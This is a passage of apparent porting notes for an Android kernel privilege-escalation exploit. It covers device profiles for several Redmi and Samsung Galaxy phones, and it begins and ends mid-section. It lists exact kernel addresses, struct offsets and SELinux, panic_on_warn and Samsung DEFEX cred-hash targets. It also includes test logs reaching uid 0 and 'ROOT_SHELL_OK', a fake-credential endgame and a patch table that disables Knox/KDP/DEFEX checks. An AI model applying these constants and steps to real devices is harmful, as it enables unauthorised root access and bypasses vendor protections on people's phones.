  `task_alloc_bytes = 0x12c0` (no `task_struct_vendor_size_setup` on 6.1).
- **F5** `selinux_state 0xffffffc00a2293d0`, `panic_on_warn 0xffffffc009fdae08`,
  `root_user 0xffffffc00a000740`, `init_user_ns 0xffffffc00a0004b0`,
  `init_ucounts 0xffffffc00a001fc8`, `init_groups 0xffffffc00a001a60`.
  `selinux_blob_off = 0x0`.
- **F6** 0 errors, `--selfcheck` 0 failures. `pcp_free = 1`: 6.1 frees the
  order-1 slab through the PCP lists, so the reclaim burst is also gated on
  `/proc/slabinfo`, as in the tested 6.1.162 Pixel profile.

### lapis — `6.1.138-android14-11-g51f8c580613d-ab13911623`

- **F1** `lapis` (Redmi Note 15 Pro 5G) `OS3.0.309.0.WPPCNXM`. 4K pages.
- **F2** kernel `sha256 06025bef4202b7635397ce29fafd0a23c780192449b641df0b0fe4be572a0bfd`;
  101 700 symbols; BTF present.
- **F3** `do_timer_create` → `bl kmem_cache_alloc` at `0xffffffc008191af4`
  → **`timer_site = 0xffffffc008191af8`**. `copy_process_low21 = 0xab680`
  (same as flourite).
- **F4/F5** identical layout and symbol values to flourite except
  `timer_site`; `selinux_state` is the same `0xffffffc00a2293d0`, so these two
  differ only in `.text`.
- **F6** 0 errors, `--selfcheck` 0 failures.

The two 6.1 devices are **different kernels**, not one profile with two names:
the `do_timer_create` call sites differ, which is exactly the kind of near-miss
`SKILL.md` F1 warns about.

---

## Redmi Note 15/17 standalone-payload variants

Four devices, four distinct kernel payloads. Three are 4G models; `brussels` is
the 5G Redmi Note 17 Pro Max. All are 4K-page builds and all were checked for
the F1 vulnerability (`posix_cpu_timers_exit` before
`exit_itimers` in `begin_new_exec`). The three 6.12 images carry
`android_arch_task_struct_size=512` in their vendor `dtb`/bootconfig, so
`task_struct_vendor_size_setup()` computes `0x1440 + 0x200 = 0x1640`; the 5.15
image has no vendor-size setup and keeps `0x1200`.

### spinel — `6.12.69-android16-6-g014ca48a80ee-ab15889839-4k`

- **F1** `spinel` (Redmi Note 15 4G) `OS3.0.303.0.WPGMIXM`. 4K pages.
- **F2** kernel `sha256 f64f20093c13ced2dd765235ae1acdc52b19fd7bb143578a883a93dc28f35896`;
  132 087 symbols; BTF present (kernel is LZ4-compressed in `boot.img`, BTF
  extracted from the decompressed Image).
- **F3** `init_posix_timers` → cache `size=0x100`; `do_timer_create` →
  `bl kmem_cache_alloc_noprof` at `0xffffffc0803718f0`
  → **`timer_site = 0xffffffc0803718f4`**. The second site at `…1c60` brackets
  the call with `current->alloc_tag` stores (profiling path).
  `copy_process` → `bl kmem_cache_alloc_node_noprof` at `0xffffffc0800e94a0`
  → **`copy_process_low21 = 0xe94a4`**.
- **F4** BTF: `cred` `0xb8` (uid `0x8`, euid `0x18`, caps `0x30`,
  security `0x80`); `task_struct` `0x1440`, cred `0x900`; `k_itimer` `0x100`,
  `it` `0x78`. `task_alloc_bytes = 0x1440 + 0x200 = 0x1640`.
- **F5** `selinux_state 0xffffffc082888890`, `panic_on_warn 0xffffffc0825dade0`,
  `root_user 0xffffffc082602170`, `init_user_ns 0xffffffc082601ef8`,
  `init_ucounts 0xffffffc082603b08`, `init_groups 0xffffffc082603638`.
  `selinux_blob_off = 0x8` (landlock contributes 8 bytes first).
- **F6** `validate_conf.py` cross-checks both call sites, the six symbols and
  the BTF sizes: 0 errors; `alloc_req_off = 0x10` matches BTF. `--selfcheck`:
  0 failures.

### charoite — `6.12.30-android16-5-g6e872b4863d6-ab13847919-4k`

- **F1** `charoite` (Redmi Note 15 Pro 4G) `OS3.0.304.0.WPFMIXM`. 4K pages.
- **F2** kernel `sha256 e4121682a5dc9e637710642eb4daaea57697f3b501a959715c4cc323f3e15e35`;
  125 378 symbols; BTF present (also LZ4-compressed in `boot.img`).
- **F3** `init_posix_timers` → cache `size=0x100`; `do_timer_create` →
  `bl kmem_cache_alloc_noprof` at `0xffffffc0801e1a10`
  → **`timer_site = 0xffffffc0801e1a14`**. The second site at `…1ec4` is the
  `current->alloc_tag` profiling path. `copy_process` calls
  `dup_task_struct`, whose `bl kmem_cache_alloc_node_noprof` at
  `0xffffffc0800d1594` returns to `0xffffffc0800d1598`
  → **`copy_process_low21 = 0xd1598`**. The second site at `…d1940` is the
  `current->alloc_tag` profiling path.
- **F4** same 6.12 BTF layout as spinel: `cred` `0xb8`, `task_struct` `0x1440`
  (cred `0x900`), `k_itimer` `0x100` (`it` `0x78`).
  `task_alloc_bytes = 0x1640` (vendor extension is 512).
- **F5** `selinux_state 0xffffffc0826784b8`, `panic_on_warn 0xffffffc0823eafe0`,
  `root_user 0xffffffc0824117a0`, `init_user_ns 0xffffffc082411528`,
  `init_ucounts 0xffffffc082413138`, `init_groups 0xffffffc082412c68`.
  `selinux_blob_off = 0x0`: unlike spinel, this kernel does not register a
  landlock cred blob.
- **F6** 0 errors, `--selfcheck` 0 failures.

### zephyr — `5.15.194-android13-8-00015-gf5526d1116e5-ab15004895`

- **F1** `zephyr` (Redmi Note 17 4G) `OS3.0.311.0.WBUMIXM`. 4K pages. At
  the time of this port it was the only 5.15 profile in the repository; the
  November-2026 batch added two more 5.15.194 payloads (vermeer, zircon),
  both blocked by the same missing config key. The release string has no
  `-4k` suffix.
- **F2** kernel `sha256 7ca3f0c9b3130813fa4d24c9017936acf25dca2c54f7eb7fa716894470aeaa51`;
  159 568 symbols; BTF present. Text/data use the `0xffffffc008…` `__pi_` base.
- **F3** `init_posix_timers` is emitted as
  `__initstub__kmod_posix_timers__386_281_init_posix_timers6.cfi` and calls
  `kmem_cache_create_usercopy("posix_timers_cache", 0x108, …)`.
  `do_timer_create` → `bl kmem_cache_alloc` at `0xffffffc00827ecd8`
  → **`timer_site = 0xffffffc00827ecdc`**. `copy_process` calls
  `dup_task_struct`, whose `bl kmem_cache_alloc` (5.15 has no `_node` variant
  here) at `0xffffffc008132d10` returns to `0xffffffc008132d14`
  → **`copy_process_low21 = 0x132d14`**. `validate_conf.py` originally only
  matched `kmem_cache_alloc.*node`, so this site was confirmed by
  `sitecheck.py` (the source register loads `task_struct_cachep`); the tool now
  falls back to the unqualified callee and confirms it automatically.
- **F4** BTF: `cred` `0xb0` — **4-byte `usage`**, uid `0x4`, euid `0x14`, caps
  `0x28`, security `0x78`; `task_struct` `0x1200`, cred `0x798`; `k_itimer`
  `0x108`, `it` `0x78`. `fork_init()` passes `0x1200` directly to
  `kmem_cache_create_usercopy`; there is no `task_struct_vendor_size_setup`,
  and `arch_task_struct_size` is absent. `pcp_free = 1`: the order-1 slab is
  freed through the PCP lists, so the same slabinfo gate as the 6.1 profiles
  is used.
- **F5** `selinux_state 0xffffffc00adbad88`, `panic_on_warn 0xffffffc00ab0add0`,
  `root_user 0xffffffc00ab32770`, `init_user_ns 0xffffffc00acde250`,
  `init_ucounts 0xffffffc00ab33ff0`, `init_groups 0xffffffc00ab33b28`.
  `selinux_blob_off = 0x0`. The `selinux_state - 8` slot is not another symbol
  (the nearest previous object is `sel_netport_hash`, `0x1800` below), so the
  `-7` store lands in padding rather than in an adjacent lock.
- **F6** 0 errors, `--selfcheck` 0 failures. BTF names the trace event
  `trace_event_raw_kmem_alloc` (not `…_kmem_cache_alloc`); `bytes_req -
  call_site` is still `0x10`, the default.
- **F7–F10** all pass against the factory Image under uid 2000, with the
  shipped binary (`b05a46ff…`): `ids 262/260/1029`, `probe recs=4096
  kept=4096`, `leak made=512 votes=512`.
- **F11 failed — configuration, not derivation.** The embedded config has
  `CONFIG_POSIX_TIMERS=y` but **no** `CONFIG_POSIX_CPU_TIMERS_TASK_WORK` and
  **no** `CONFIG_HAVE_POSIX_CPU_TIMERS_TASK_WORK`. All six plants log
  `pcp reclaim go (slab 8711 -> 4805, 21-24ms)`, `free at ~1.2s send ok=2765
  err=0`, `free_seen=1 burst hit=1`, `reaping`, `write mode=zero
  target=…+0x4`, then `[!] plant N left child uid=2000`. `hit=1` shows the
  page was reclaimed; it does not show `rb_erase` ran on the payload, and
  without task-work expiry it never does — the timer is handled inline in
  tick/IRQ context and `posix_cpu_timers_exit` only runs `cleanup_timers()`.
  This is the same block as the 5.10/5.15 kernels in the 2026 Xiaomi batch
  section, and it is the reason the older 5.15 uid-2000 "miss" was
  misdiagnosed as a plant-timing problem. The profile remains valid for a
  kernel that has the option (or for a device build that enables it); on
  this build F11 cannot pass.


### samsung a15xzh — `5.15.189-android13-8-33641424` (Samsung mode)

`conf/cve-2026-98260/unsupported/samsung-a15xzh-5.15.189.conf`, for the Samsung Galaxy A15 5G
(SM-A1560). This is the first 5.15 **Samsung** profile and the second profile
under `conf/cve-2026-98260/samsung/`.

- **F1** `samsung/a15xzh/a15x:16/BP4A.251205.006/A1560ZHSAEZG1`, kernel
  `5.15.189-android13-8-33641424`. 4K pages (`CONFIG_ARM64_4K_PAGES`,
  `CONFIG_ARM64_VA_BITS=39`), `CONFIG_SECURITY_DEFEX=y`, `CONFIG_KDP=y`,
  `CONFIG_KDP_CRED=y`, `CONFIG_SAMSUNG_GKI_KERNEL=y`, `CONFIG_SLUB`.
- **F2** factory `boot.img`
  `sha256 9800789fd2f7b169ba3f51de9613e5776850f8096e23570111496537b1e65a81`;
  `Image` `9dddd18f619c234c5a97e70b5fccdd11e43814b0b28dfa417392fa1dd2b8c6fb`;
  `vmlinux.elf` `7ce467e5a558de5391d405bf060362a024c502690533425ab8327fea51ac93df`;
  BTF `de165b42879670423c358958a3b879c55be048d5121aacf4054ba7b2826b0f30`.
  Booted in QEMU it reports exactly the three F2 slabinfo lines the profile
  predicts: `posix_timers_cache` object `264` (`0x108`) at `pagesperslab 2`
  (order 1), `task_struct` `4608` (`0x1200`), `cred_jar` `192` (`0xc0`).
- **F3** `init_posix_timers` is
  `__initstub__kmod_posix_timers__387_281_init_posix_timers6`, which calls
  `kmem_cache_create_usercopy("posix_timers_cache", 0x108, …)`.
  `do_timer_create` → `bl kmem_cache_alloc` at `0xffffffc0082048c0`
  → **`timer_site = 0xffffffc0082048c4`**. `copy_process` calls
  `dup_task_struct`, whose `bl kmem_cache_alloc` (5.15 has no `_node` variant
  here) at `0xffffffc0080c9ea4` returns to `0xffffffc0080c9ea8`
  → **`copy_process_low21 = 0xc9ea8`**.
- **F4** BTF: `cred` `0xb0` — **4-byte `usage`**, uid `0x4`, euid `0x14`, caps
  `0x28`, security `0x78`, user `0x80`, user_ns `0x88`, ucounts `0x90`, groups
  `0x98`; `task_struct` `0x1200`, cred `0x798`; `k_itimer` `0x108`, `it`
  `0x78`. `cred_init` requests `0xb0`, which SLUB rounds to `0xc0`
  (`cred_alloc`). `fork_init` passes `0x1200` and there is no
  `task_struct_vendor_size_setup`, so `task_alloc_bytes = 0x1200`.
  `pcp_free = 1` for the same reason as zephyr: 5.15 frees the order-1 slab
  through the PCP lists.
- **F5** `selinux_state 0xffffffc00abcded8`, `panic_on_warn 0xffffffc00a8dadd0`,
  `root_user 0xffffffc00a901410`, `init_user_ns 0xffffffc00aa6cda8`,
  `init_ucounts 0xffffffc00a902828`, `init_groups 0xffffffc00a9024b0`; all six
  re-verified equal to `nm`. `selinux_blob_off = 0x0` and
  `selinux_sid_kernel = 1` from `blobsim2.py` (effective LSM order
  `capability, integrity, selinux`; only selinux carries a 32-byte cred blob).
  DEFEX does not register a cred blob.
- **F5 Samsung** `defex_creds_hash = 0xffffffc00ac53740`:
  `get_task_creds` indexes it directly as an 8-byte array for `pid <= 0x8000`,
  and `creds_fast_hash_init` zeroes `0x40000` bytes there.
- **F1 vulnerability** `begin_new_exec` still calls `posix_cpu_timers_exit`
  (`0xffffffc0084c8e4c`) before `exit_itimers` (`0xffffffc0084c8e5c`).
- **F6** `validate_conf.py` 0 errors, `--selfcheck` 0 failures.
- **F7–F10** pass in QEMU against the factory `Image`, first attempt:
  `target` prints `timer_site=0xffffffc0082048c4` and `samsung=1`; `ids`
  `page_alloc=263 page_free=261 pairs=1029`; `probe` votes
  `base=0xffffff7fc0000000` with `pair … agree=1`; `leak` 512/512 votes.
- **F11 blocked: no `CONFIG_POSIX_CPU_TIMERS_TASK_WORK`.** The 5.15 arm64
  kernel does not select `HAVE_POSIX_CPU_TIMERS_TASK_WORK`, so the
  `exit_itimers` position is never reached from the timer-free path this
  exploit arms. The old `resuid=0/0/0` line here is a pre-uid-2000,
  root-harness run and is not evidence. Unsupported by configuration; do not
  retry (see the config-gate section).
- **Samsung endgame** verified separately under `--samsung fake`: the
  `defex_hash` stage clears `creds_fast_hash[105]`, the `fake_cred` stage
  plants the fake cred and `selinux_state`, then `fake_uid`/`fake_euid` repair
  it; the worker reports `uid=0 euid=0` and reaches the KDP-safe init-domain
  step. `ksud` and an SELinux policy are not in the QEMU initramfs, so the
  late-load itself stops at `ksud missing` exactly as designed (F12/F13 stay
  pending on a device).
- **QEMU boot note** the factory `Image` cannot boot under `qemu-system-aarch64`
  unmodified: RKP/KDP/DEFEX call the phone's Knox hypervisor via `_uh_call`,
  which does not exist there, so the boot dies in
  `map_kernel_text_segment`, `kdp_init`/`prepare_ro_creds`, and the DEFEX
  signature gate. Verification therefore used a **throwaway, patched copy**
  (`/tmp/opencode/a15/Image.qemu`) with those vendor hooks neutralised. The
  derived constants were never taken from it, and the factory artifacts in
  `sam_a1560/` stay unmodified. This is the same class of QEMU-only shim the
  harness uses for every other profile; it is not a profile change.

### samsung s26fe — `6.6.127-android15-8-abogkiS741BXXS3AZK1-4k` (Samsung mode)

`conf/cve-2026-98260/samsung/samsung-s26fe-6.6.127.conf`, for the Samsung Galaxy S26 FE
(SM-S741B, Exynos, EUX firmware `S741BXXS3AZK1`, Android 17). This is the first
6.6 Samsung profile and the third profile under `conf/cve-2026-98260/samsung/`.

- **F1** banner `Linux version 6.6.127-android15-8-abogkiS741BXXS3AZK1-4k`
  (kleaf/clang 18, `#1 SMP PREEMPT Tue Nov  3 23:55:17 UTC 2026`), 4K pages
  (`file` reports the `Image` as 4K). The `release_prefix` in the conf is the
  full banner, so no other Samsung 6.6 build can match it: the S25 series
  ships `6.6.127-android15-8-p87b1ce1-…-4k`, whose text addresses differ, and
  `release_prefix_matches()` cuts at `-` boundaries.
- **F2** factory `boot.img`
  `sha256 373aa4c18fafbf6811d74e5d2b779a5c8846b0863ae8bd0d5e8cf1c09ad2481b`;
  `Image` `b936ad4eb99164de807b9027f356ca7f5b64b88bc2f07e6bbe79bf0607a2ad2f`;
  `.BTF` `2d5a2d3dc78ccc93ba1d49996bbd0dffbe5416e57d98ad024cfae170ffd51943`.
  `vmlinux-to-elf` reconstructs the kallsyms ELF at base `0xffffffc080000000`
  with **115 121 symbols**. Unlike the a15xzh 5.15 kernel, this Image boots
  unmodified in QEMU — no KDP/RKP shim needed.
- **F1 vulnerability** `begin_new_exec` calls `exec_mmap`
  (`0xffffffc0803d9564`), `exec_task_namespaces` (`…9594`),
  **`posix_cpu_timers_exit`** (`…95ac`), `exit_itimers` (`…95bc`) — the
  vulnerable order.
- **F3** `init_posix_timers` creates the cache with `mov w1, #0x108` and
  stores it at `posix_timers_cache` (`0xffffffc082580d60`); `do_timer_create`
  → `bl kmem_cache_alloc` (the non-`_noprof` name on 6.6) at
  `0xffffffc08019727c`, the register feeding `x0` being
  `ldr x0, [x20, #0xd60]` from that same global (dataflow-verified by
  `sitecheck.py`) → **`timer_site = 0xffffffc080197280`**. It is the only
  `kmem_cache_alloc` site in the function (`…71d8`–`…76e4`); 6.6 has no
  `alloc_tag` profiling path. `copy_process` calls `dup_task_struct`
  (`bl` at `0xffffffc0800ac898`), whose
  `bl kmem_cache_alloc_node(task_struct_cachep)` at `0xffffffc0800ad470`
  returns to `0xffffffc0800ad474`
  → **`copy_process_low21 = 0xad474`**.
- **F4** BTF: `cred` `0xb8` — **8-byte `atomic_long usage`**, uid `0x8`, euid
  `0x18`, securebits `0x28`, caps `0x30`, security `0x80`, user `0x88`,
  user_ns `0x90`, ucounts `0x98`, group_info `0xa0`; `task_struct` `0x12c0`,
  cred `0x820`; `k_itimer` `0x108`, `it` `0x78` → `timer_node_off = 0x78`.
  `cred_init: mov w1, #0xb8` → SLUB rounds to `0xc0` (`cred_alloc`).
  `task_struct_vendor_size_setup` exists (`mov w9, #0x12c0`, vendor cap
  `0x200`) but the image does not set `android_arch_task_struct_size`, so
  `task_alloc_bytes = 0x12c0`.
- **F5** `selinux_state 0xffffffc08259f7f8`, `panic_on_warn 0xffffffc08233ac0c`,
  `root_user 0xffffffc08235f0a0`, `init_user_ns 0xffffffc08235ee10`,
  `init_ucounts 0xffffffc082360c70`, `init_groups 0xffffffc082360600`; all six
  re-verified equal to `nm`. `selinux_state - 8` is
  `avc_latest_notif_update.notif_lock`, so the `-7` store lands on
  `enforcing`'s low byte as on every other profile. `selinux_blob_off = 0x0`
  (`blobsim2.py`: effective order `capability, safesetid, selinux, bpf,
  integrity`; only selinux has a 32-byte `lbs_cred`; no landlock cred blob on
  6.6) and `selinux_sid_kernel = 1`.
- **F5 Samsung** `defex_creds_hash = 0xffffffc082623e28`: this build names the
  fast table `creds_fast_hash` (its own symbol, `creds_hash + 0x40000`).
  `get_task_creds` indexes it directly as an 8-byte array for `pid <= 0x8000`
  (`cmp w23, #0x8, lsl #12` → `add x9, x9, x23, lsl #3`) and falls back to the
  bucket chain above it.
- **F6** `validate_conf.py` 0 errors (`timer_site` and `copy_process_low21`
  match the vmlinux, 6/6 symbols, `alloc_req_off 0x10` matches BTF);
  `--selfcheck` 0 failures on the host build; `target` mode prints
  `target=lynx`, `samsung=1`, exit 0; a foreign banner
  (`…abogkiS931BXXUDDZJB-4k`, the S25 Ultra kernel) is refused with
  `conf release prefix mismatch` and no kernel access.
- **F7–F11** all pass in QEMU against the **unmodified factory `Image`**
  (`logs/mass-s26fe.json` for the pre-uid-2000 sweep, and
  `logs/mass-recl.json` — the 27-profile re-run after the spray-write fix and
  pool recycle — where s26fe's row is the second `PASS` entry): slabinfo
  reports `posix_timers_cache` object `264` (`0x108`) at `pagesperslab 2`
  (order 1) and `task_struct` `4800` (`0x12c0`); `target` prints
  `timer_site=0xffffffc080197280` and `samsung=1`; `ids`
  `page_alloc=275 page_free=273 pairs=1029`; `probe` votes
  `base=0xffffff7fc0000000` with `pair pfn` `agree=1`, `recs=4096 kept=4096`;
  `leak` 512/512 votes.

  **F11 evidence.** `mass-recl.json` (2026-11-13) and `mass-s26fe.json`
  (2026-11-18) are both pre-rule: the first records a bare `PASS` with no
  `resuid=` suffix and the second `FAIL(plant)`, so neither is evidence.
  s26fe was re-run on 2026-11-28 with the canonical binary and now has
  `PASS(resuid=0/0/2000)` plus the transcript
  `logs/samsung-s26fe-6.6.127.f11-pass.log` (`free_seen=1 burst hit=1`,
  `child report uid=0 euid=2000 … resuid=0/0/2000`, `ROOT_SHELL_OK`).
- **Samsung endgame** under `--samsung fake`: `defex_hash` clears
  `creds_fast_hash[pid]`, the `fake_cred` stage plants the fake cred, then
  `selinux_state` and the uid/euid repair writes run, and the worker reaches
  `uid=0 euid=0` with `setuid(0)=0 errno=0 resuid=0/0/0`; the late-load then
  stops at `ksud missing` exactly as designed (F12/F13 stay pending on a
  device; the QEMU initramfs has no ksud or coreutils for the stage script).
  Completing the five-plant chain in QEMU needed the spray-write fix and the
  per-attempt pool recycle below — the plain race means per-plant bursts miss
  roughly half the time, so a miss must be recoverable, not fatal. See
  [the spray-write fix](#samsung--spray-write-fix) that this chain exposed.
- **QEMU note** the factory `Image` boots under `qemu-system-aarch64` as-is;
  Samsung's DEFEX logs `[DEFEX] Normal mode` and its Knox `uh_log` device
  initialises, unlike the a15xzh 5.15 kernel that needed the vendor-hook
  shim.
- **QEMU harness** (harness-only, outside this repo — `work/qemu/` in the
  port tree): `mass.py` now accepts Samsung profiles' full-banner
  `release_prefix` and scans `conf/cve-2026-98260/samsung/` alongside `conf/cve-2026-98260/dirty/`; the
  initramfs `init` raises `net.core.{wmem,rmem}_max` to `1048576` because
  `SO_SNDBUF 16 MB` is otherwise clamped to the default 212 992 (~416 KB per
  socket), which starves plant 2. 16 MB sysctls fail (RAM exhaustion in the
  8 GB guest), 4 MB regressed vs 1 MB. End-to-end chain command:
  `qemu-system-aarch64 -M virt -cpu max -m 8192 -smp 4 -kernel
  work/xi/s26fe-boot/Image -initrd initramfs.cpio.gz -append
  "... qconf=samsung-s26fe-6.6.127.conf qargs=--samsung qmode=fake"`.

### samsung s25edge — `6.6.127-android15-8-p87b1ce1-abogkiS937BXXUBDZJB-4k` (Samsung mode)

`conf/cve-2026-98260/samsung/samsung-s25edge-6.6.127.conf`, for the Samsung Galaxy S25 Edge
(SM-S937B, Snapdragon, EUX firmware `S937BXXUBDZJB`, Android 17, patch
2026-10, 4K pages). This is the fourth profile under `conf/cve-2026-98260/samsung/` and the
first S25-series one. The S25 family (Edge / S25 / S25+ / S25 Ultra) ships the
`p87b1ce1` 6.6.127 build, which is **not** the S741B S26 FE kernel: it shares
the 6.6 cred/task layout, but every text address differs, so all values below
were re-derived from the SM-S937B factory `boot.img`.

- **F1** banner `Linux version 6.6.127-android15-8-p87b1ce1-abogkiS937BXXUBDZJB-4k`
  (kleaf/clang 18, `#1 SMP PREEMPT Mon Oct 19 08:38:43 UTC 2026`), 4K pages.
  The vulnerable `begin_new_exec` order is intact — `exec_mmap`
  (`bl 0x…3d83dc` at `0x…3d8098`) and `exec_task_namespaces` (`bl
  0x…0e23fc` at `0x…3d80c8`) still run **before** `posix_cpu_timers_exit`
  (`bl 0x…197540` at `0x…3d80e0`) and `exit_itimers` (`bl 0x…195324` at
  `0x…3d80f0`).
- **F2** factory `boot.img`
  `sha256 92d60266452e1c5a55716e421da0e5f97c5d03eb80acac07043a7c5b94eff758`;
  extracted `Image`
  `6f84635078366d575e09c4ef0413327fecb0366147a90783c979153919cf67ec`;
  `.BTF` `f7e64d2abe8281e047cf04f108239f0d07c8629aa0c899584090feec0e3e9968`.
  `vmlinux-to-elf` reconstructs the kallsyms ELF at base `0xffffffc080000000`
  with **115 126 symbols**. The S25 Edge `.BTF` matches the other S25-series
  images; the kernel is the `p87b1ce1` build, not `abogkiS741BXXS3AZK1`.
- **F3** `timer_site = 0xffffffc0801962b0`: the `do_timer_create` →
  `kmem_cache_alloc(posix_timers_cache)` site, dataflow-verified with
  `sitecheck.py` (the call loads `x0` from `0xffffffc082581d60`, the
  `posix_timers_cache` pointer, and `init_posix_timers` sets `w1 = #0x108`,
  matching BTF `sizeof(struct k_itimer)`). `copy_process_low21 = 0xac474`:
  the return address of `bl kmem_cache_alloc_node(task_struct_cachep)` at
  `0xffffffc0800ac470` (called from `copy_process+0x11c`,
  `bl 0xffffffc0800ab898`).
- **F4** BTF: `struct cred` is `0xb8` with an 8-byte `usage` at `0x0`, `uid
  0x8`, `euid 0x18`, `securebits 0x28`, `cap_inheritable 0x30`, `security
  0x80`, `user 0x88`, `user_ns 0x90`, `ucounts 0x98`, `group 0xa0`; `cred_init`
  sets `w1 = #0xb8` and `cred_jar` rounds the object to `0xc0`. `task_struct`
  is `0x12c0` with `cred` at `+0x820`; `k_itimer` is `0x108` with the
  `cpu_timer` node at `+0x78`. `task_struct_vendor_size_setup` exists
  (memparse gate, min `0x200`) but the factory image never sets
  `android_arch_task_struct_size`, so no vendor extension:
  `task_alloc_bytes = 0x12c0`.
- **F5** `selinux_state 0xffffffc0825a0810` (its `-8` is
  `avc_latest_notif_update.notif_lock`, confirming the base),
  `panic_on_warn 0xffffffc08233ac0c`, `root_user 0xffffffc08235f220`,
  `init_user_ns 0xffffffc08235ef90`, `init_ucounts 0xffffffc082360d18`,
  `init_groups 0xffffffc082360780`. DEFEX `creds_fast_hash` is its own symbol
  at `0xffffffc082624f80` (`creds_hash 0xffffffc0825e4f80` + `0x40000`), which
  `get_task_creds` indexes directly for `pid <= 0x8000`. LSM order is
  `capability,safesetid,selinux,bpf,integrity`; only SELinux has a 32-byte
  `lbs_cred`, so `selinux_blob_off = 0x0`, `selinux_sid_kernel = 1`.
- **F6** `validate_conf.py`: 0 errors (call site and `copy_process` low21
  match the vmlinux, 6/6 symbols, `alloc_req_off 0x10` matches BTF; worst
  object node `0x1f68` / cred end `0x2038` spills, retry path).
  `--selfcheck` 0 failures on the throwaway host build; `target` prints
  `target=lynx`, `device=unknown`, the full banner, `pagesize=4096`,
  `timer_site=0xffffffc0801962b0`, `samsung=1`, exit 0. A foreign S25-series
  banner (`…abogkiS938BXXUDDZJB-4k`, S25 Ultra) is refused with
  `conf release prefix mismatch`. All 26 bundled confs still validate with
  0 errors.
- **F7–F11** all pass in QEMU on the **first attempt**
  (`logs/mass-s25edge.json`), against the factory kernel booted through the
  QEMU-only vendor-hook shim described below. Slabinfo reports
  `posix_timers_cache` object `264` (`0x108`), 31 objects at `pagesperslab 2`
  (order 1), `task_struct` `4800` (`0x12c0`) and `cred_jar` `192` (`0xc0`);
  `target` prints the banner, `pagesize=4096` and
  `timer_site=0xffffffc0801962b0`; `ids` `page_alloc=275 page_free=273
  pairs=1029`; `probe` `recs=4096 kept=4096` with
  `base=0xffffff7fc0000000` and `pair … agree=1`; `leak` 512/512 votes;
  verify reaches `child report uid=0 euid=2000 setuid(0)=0 errno=0
  resuid=0/0/2000` and `ROOT_SHELL_OK` (re-run 2026-11-28 under the uid-2000
  rule, transcript `logs/samsung-s25edge-6.6.127.f11-pass.log`).
- **Samsung endgame** under `--samsung fake` (same QEMU shim; harness log
  `logs/samsung-s25edge-fake.log`): `defex_hash`
  clears `creds_fast_hash[134]`, the `fake_cred` stage plants the fake cred
  and `selinux_state`, the SELinux plant landed on attempt 3
  (`[ksu] panic_on_warn=0`) — the other two bursts missed and were held, as
  designed — then the uid/euid repair writes run and the worker reports
  `uid=0 euid=0; preparing KDP-safe exec`, `setuid(0)=0 errno=0
  resuid=0/0/0`. The late-load stops at `ksud missing` / `KSU_MISSING`
  exactly as designed (the QEMU initramfs has no ksud or coreutils), then the
  process parks with the fake-cred page held. F12/F13 stay pending on a
  device.
- **QEMU note** the factory `Image` does **not** boot under
  `qemu-system-aarch64` unmodified (same class of failure as a15xzh): RKP
  issues `hvc #0` in `rkp_robuffer_init`'s `uh_call` trampoline and the
  hypervisor-backed page-table/RO-cred/DEFEX paths have no hypervisor to talk
  to. Verification used a **throwaway patched copy**
  (`/tmp/opencode/s25edge/Image.qemu`, built by `mkshim.py` next to it; both
  are also kept under `work/s25edge/qemu-shim/` in the port tree so the run
  can be reproduced); the factory artifacts in `work/s25edge/` stay unmodified
  and **no constant was derived from the shim**. Five one-word patches,
  static VA → file offset = VA − `0xffffffc080000000`:

  | VA | original | shim | why |
  |---|---|---|---|
  | `0xffffffc080037874` | `smc #0` (`d4000003`) | `mov x0,xzr` (`aa1f03e0`) | `uh_call` returns 0 (success) instead of trapping |
  | `0xffffffc08003a4dc` | `blr x8` (`d63f0100`) | `bl early_pgtable_alloc` (`947ac66d`) | PGD-level allocator fallback; RKP hands out hypervisor page tables |
  | `0xffffffc08003a7bc` | `blr x8` (`d63f0100`) | `bl early_pgtable_alloc` (`947ac5b5`) | lower-level allocator call site (same reason) |
  | `0xffffffc081ee0630` | `mov w8,#1` (`52800028`) | `mov w8,#0` (`52800008`) | leaves `kdp_enable = 0`; the stock `get_cred()`/`copy_creds()` path runs instead of `prepare_ro_creds()` |
  | `0xffffffc081f124f8` | `tbz w0,#0,…` (`36000080`) | `b` to the existing unlocked-boot return (`14000001`) | `defex_load_rules` skips the hypervisor-signed rules file |

  The failure ladder, for anyone re-deriving the shim: unmodified → `hvc #0`
  undefined instruction in `rkp_robuffer_init`; with only the `uh_call`
  patch → `BUG` in `__create_pgd_mapping+0x798` (RKP allocator returns 0, so
  the installed table descriptor has no valid address); patching one
  allocator site → prefetch abort on the EL1h vector (the unmapped
  `_stext.._text_end` range); patching both → `prepare_ro_creds` panics with
  `KDP Call failed` (the hypervisor is supposed to fill the RO-cred
  pointers); with `kdp_enable = 0` → `defex_load_rules` panics with
  `[DEFEX] Signature mismatch`; with both → userspace. `rkp_init` still runs
  and `[DEFEX] Normal mode` still logs.
- **QEMU harness** (harness-only, outside this repo — `work/qemu/` in the
  port tree): `mass.py` grew an explicit `--image <path>` override so the
  throwaway shim can be booted for one profile without touching the factory
  Image under `xi/<dev>-boot/`. The conf constants are still the factory
  ones; the boot banner is read from the image actually booted.

### samsung s23 — `5.15.197-android13-8-34343818-abS911BXXUAGZIF` (Samsung mode)

`conf/cve-2026-98260/unsupported/samsung-s23-5.15.197.conf`, for the Samsung Galaxy S23 (SM-S911B,
Snapdragon 8 Gen 2, EUX firmware `S911BXXUAGZIF`, Android 17, patch 2026-10, 4K
pages). This is the second 5.15 Samsung profile after `a15xzh` and the first
S23-series one. The S23+ / S23 Ultra share the `34343818` build number but ship
different `ab` firmware strings and different text layouts (their `Image`
hashes differ), so `release_prefix` pins the full banner including the
`abS911BXXUAGZIF` suffix.

- **F1** banner `Linux version 5.15.197-android13-8-34343818-abS911BXXUAGZIF`
  (clang 14.0.7, `#1 SMP PREEMPT Sun Sep 27 23:09:20 UTC 2026`), 4K pages,
  VA39. The embedded IKCONFIG confirms `ARM64_4K_PAGES=y`, `ARM64_VA_BITS=39`,
  `SECURITY_DEFEX=y`, `KDP=y`, `KDP_CRED=y`, `SLUB=y`. The vulnerable
  `begin_new_exec` order is intact — `bl exec_mmap` at
  `0xffffffc0084cb224`, then `bl posix_cpu_timers_exit` at
  `0xffffffc0084cb240`, then `bl exit_itimers` at
  `0xffffffc0084cb250`.
- **F2** factory `boot.img`
  `sha256 64213bb16804c1cf50d1808c5f9a7c50be45ad9f928925054c4add24c410c226`;
  extracted `Image`
  `21c6a686b8e73f9eb90b86126eb07a73d3706e751b7fda049d158cc86539db75`;
